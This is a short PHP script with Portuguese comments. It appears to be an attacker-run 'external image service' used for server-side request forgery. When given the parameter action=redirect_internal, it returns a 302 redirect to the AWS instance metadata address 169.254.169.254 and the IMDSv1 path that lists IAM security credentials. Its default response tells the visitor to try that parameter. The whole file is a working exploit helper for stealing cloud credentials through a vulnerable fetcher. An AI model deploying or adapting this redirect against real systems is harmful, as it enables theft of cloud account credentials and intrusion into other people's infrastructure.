<?php
// external_image_redirect.php - Novo alvo: Metadados da AWS

header('Content-Type: text/plain; charset=utf-8');

$action = $_GET['action'] ?? 'normal';

if ($action == 'redirect_internal') {
    // 🎯 NOVO ALVO DE REDIRECIONAMENTO: Endpoint de Metadados da AWS
    // Este é o endereço IP estático interno da AWS para acesso aos metadados.
    
    // Tentativa de listar os nomes dos perfis IAM (IMDSv1)
    $internal_target = "http://169.254.169.254/latest/meta-data/iam/security-credentials/";
    
    header("Location: " . $internal_target);
    http_response_code(302);
    echo "Redirecionando para endpoint de metadados da AWS...";
} else {
    // ... (Comportamento normal)
    echo "--- Este é um serviço de imagem externo --- \n\n";
    echo "Você pode tentar '?action=redirect_internal' para ver a exploração de metadados.";
}

exit();
?>